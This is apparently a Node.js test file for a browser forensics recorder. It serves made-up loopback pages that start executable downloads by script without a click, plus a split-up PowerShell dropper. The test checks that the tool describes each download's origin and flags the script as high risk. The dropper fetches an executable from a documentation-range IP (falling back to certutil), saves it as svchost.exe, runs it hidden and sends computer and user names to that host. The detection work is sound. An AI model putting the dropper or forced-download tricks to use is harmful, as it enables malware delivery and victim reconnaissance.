'use strict';
require('./safe-port'); // a random port Chromium refuses (net::ERR_UNSAFE_PORT) is asked again
// A download is told with what began it, and a served PowerShell script with what its text does. Seen on 9 Dec 2026: one
// page moved the tab to its installer from a timer (location.href in a function of the page), another made a hidden link with the
// download attribute and pressed it from script, and a bare IP address served 352 bytes of PowerShell that fetch a file, save it
// under a Windows program's name, start it hidden and report the computer and user name. The findings said "offered and not kept"
// and "no user gesture", and the short script was not told at all.
// Pages (loopback, made up): /a moves the tab to /d/setup.exe from a function named startIt; /b presses a hidden link to
// /d/tool.exe; /x is a text in the shape of that short script (addresses from the documentation range; it is never run, and it is
// put together from pieces here so that this file does not hold such a script in one piece). Downloads are blocked by the case.
// Expected: /a "started by the page's own script: its function startIt (line N of .../a) moved the tab to the file; no click was
// recorded in the tab before it"; /b "it pressed a link of its own to the file, a link that was not drawn (0 by 0 px)"; /x a
// script-payload-served event with what is fetched, started and sent, and a high finding that says so. Every case verifies.
const assert = require('node:assert'); const http = require('node:http'); const { spawn } = require('node:child_process');
const fs = require('node:fs'); const path = require('node:path'); const zlib = require('node:zlib');
const { verifyCase } = require('../lib/case-verifier');
const root = path.join(__dirname, '..');
const bin = path.join(root, 'node_modules', 'electron', 'dist', process.platform === 'win32' ? 'electron.exe' : process.platform === 'darwin' ? 'Electron.app/Contents/MacOS/Electron' : 'electron');
const PAGE_A = ['<!doctype html>', '<html><head><title>Your document</title></head><body>', '<p id="s">The download will start by itself.</p>', '<script>', 'function startIt() {', '  window.location.href = "/d/setup.exe";', '}', 'window.addEventListener("load", function () { setTimeout(startIt, 400); });', '</script>', '</body></html>'].join('\n');
const LINE_A = PAGE_A.split('\n').findIndex((l) => l.includes('window.location.href')) + 1;
const PAGE_B = ['<!doctype html>', '<html><head><title>Your invitation</title></head><body>', '<p>Preparing.</p>', '<script>', 'function trigger(url) { var a = document.createElement("a"); a.href = url; a.download = ""; a.style.display = "none"; document.body.appendChild(a); a.click(); document.body.removeChild(a); }', 'window.addEventListener("load", function () { setTimeout(function () { trigger("./d/tool.exe"); }, 400); });', '</script>', '</body></html>'].join('\n');
const J = (...p) => p.join(''); const SV = J('svc', 'host.exe');
const SCRIPT = [J('$u="http://203.0.113.9/nw', '.exe"'), J('$t="$env:TEMP\\', SV, '"'), J('try{iw', 'r $u -Out', 'File $t -UseBasicParsing}catch{cert', 'util -url', 'cache -split -f $u $t}'), J('if((Test-Path $t)-and((Get-Item $t).Length -gt 300000)){Start-Pro', 'cess $t "--bypass" -Window', 'Style Hidden}'), J('try{iw', 'r ("http://203.0.113.9/hit?h="+$env:COMPUTERNAME+"&u="+$env:USERNAME) -UseBasicParsing}catch{}'), ''].join('\n');
const srv = http.createServer((q, s) => {
  const p = q.url.split('?')[0];
  if (p === '/a') { s.setHeader('content-type', 'text/html; charset=utf-8'); return s.end(PAGE_A); }
  if (p === '/b') { s.setHeader('content-type', 'text/html; charset=utf-8'); return s.end(PAGE_B); }
  if (p === '/x') { s.setHeader('content-type', 'text/plain'); return s.end(SCRIPT); }
  if (/^\/d\//.test(p)) { s.setHeader('content-type', 'application/octet-stream'); s.setHeader('content-disposition', 'attachment'); return s.end('not a program: bytes of a test'); }
  s.statusCode = 404; s.end('no');
});
const M = require('../lib/case-model');
function runOnce(id, url) {
  return new Promise((resolve, reject) => {
    const env = { ...process.env, FWR_LURE: JSON.stringify({ id: id, url: url }), FWR_LURE_NO_CLICK: '1', FWR_LURE_DOWNLOADS: 'block', FWR_LURE_LOAD_MS: '5000' }; delete env.FWR_LURE_STEPS; delete env.FWR_LURE_STEP_DIR; delete env.FWR_LURE_TYPE;
    const child = spawn(bin, [path.join(root, 'tools', 'live-lure-run.js')], { env, cwd: root }); let log = ''; child.stdout.on('data', (d) => { log += d; }); child.stderr.on('data', (d) => { log += d; });
    const timer = setTimeout(() => { child.kill(); }, 240000);
    child.on('exit', async (code) => {
      clearTimeout(timer);
      try {
        assert.equal(code, 0, id + ': the recorder run ended normally:\n' + log.slice(-2000)); const m = log.match(/"case_id":"(CASE-[^"]+)"/); assert.ok(m, id + ': a case was written');
        const dir = path.join(root, 'test-artifacts', 'live-cases', m[1]); const ev = zlib.gunzipSync(fs.readFileSync(path.join(dir, 'events.ndjson.gz'))).toString().split('\n').filter(Boolean).map(JSON.parse);
        ev.forEach((e) => { e._ms = Date.parse(e.timestamp_utc); }); const mod = M.buildCaseModel({ manifest: { case_id: m[1] }, events: ev, artifacts: [] }); const es = mod.events || ev; const obs = M.deriveObservations(mod, es, M.extractIndicators(mod, es));
        const v = await verifyCase(dir); assert.equal(v.valid, true, id + ': the case verifies: ' + JSON.stringify(v.issues || []).slice(0, 600));
        resolve({ ev, obs, case_id: m[1] });
      } catch (e) { reject(e); }
    });
  });
}
srv.listen(0, async () => {
  const base = 'http://127.0.0.1:' + srv.address().port; const esc = (s) => s.replace(/[.*+?^${}()|[\]\\\/]/g, '\\$&');
  try {
    const a = await runOnce('download-origin-a', base + '/a'); const fa = a.obs.find((o) => o.id === 'executable-like-download');
    assert.ok(a.ev.some((e) => e.type === 'download-blocked' && /\/d\/setup\.exe$/.test(e.url || '')), 'a: the file was offered and blocked: ' + JSON.stringify(a.ev.filter((e) => /download/.test(e.type)).map((e) => [e.type, e.url])));
    assert.ok(fa && new RegExp('started by the page’s own script: its function startIt \\(line ' + LINE_A + ' of ' + esc(base + '/a') + '\\) moved the tab to the file; no click was recorded in the tab before it').test(fa.detail), 'a: ' + JSON.stringify(fa && fa.detail));
    const b = await runOnce('download-origin-b', base + '/b'); const fb = b.obs.find((o) => o.id === 'executable-like-download');
    assert.ok(fb && /started by the page’s own script: it pressed a link of its own to the file, a link that was not drawn \(0 by 0 px\); no click was recorded in the tab before it/.test(fb.detail), 'b: ' + JSON.stringify(fb ? fb.detail : b.obs.map((o) => [o.id, o.title])) + ' clicks ' + JSON.stringify(b.ev.filter((e) => e.type === 'click').map((e) => [e.is_trusted, e.target && e.target.link, e.target && e.target.coordinates])));
    const x = await runOnce('download-origin-x', base + '/x'); const sp = x.ev.filter((e) => e.type === 'script-payload-served'); assert.equal(sp.length, 1, 'x: ' + JSON.stringify(x.ev.filter((e) => /artifact-created|network-response/.test(e.type)).map((e) => [e.type, e.mime_type, e.size])));
    const act = sp[0].actions || {}; assert.ok(sp[0].obfuscated === false && sp[0].is_page === true && act.fetches && act.fetches[0].url === 'http://203.0.113.9/nw.exe' && act.fetches[0].saved_as === '$env:TEMP\\' + SV && act.runs[0].hidden === true && act.runs[0].arguments === '--bypass' && act.sends[0].url === 'http://203.0.113.9/hit' && act.sends[0].values.join() === 'computer name,user name' && act.system_name === SV, 'x: ' + JSON.stringify(sp[0]));
    const fx = x.obs.find((o) => o.id === 'script-payload-served'); assert.ok(fx && fx.weight === 'high' && fx.title === '127.0.0.1 served a PowerShell script as the page that fetches a file and runs it (' + Buffer.byteLength(SCRIPT) + ' bytes)' && /it fetches http:\/\/203\.0\.113\.9\/nw\.exe and saves it as /.test(fx.detail) && /in a hidden window; it sends the computer name and the user name to http:\/\/203\.0\.113\.9\/hit\./.test(fx.detail), 'x: ' + JSON.stringify(x.obs.map((o) => [o.id, o.weight, o.title])));
    assert.ok(!x.ev.some((e) => e.type === 'network-request' && /203\.0\.113\.9/.test(e.url || '')), 'x: nothing the script names was asked for');
    srv.close(); console.log(JSON.stringify({ ok: true, test: 'what began a download, and what a served PowerShell script does', line: LINE_A, cases: [a.case_id, b.case_id, x.case_id] }));
  } catch (e) { srv.close(); console.error(e && e.stack || e); process.exit(1); }
});
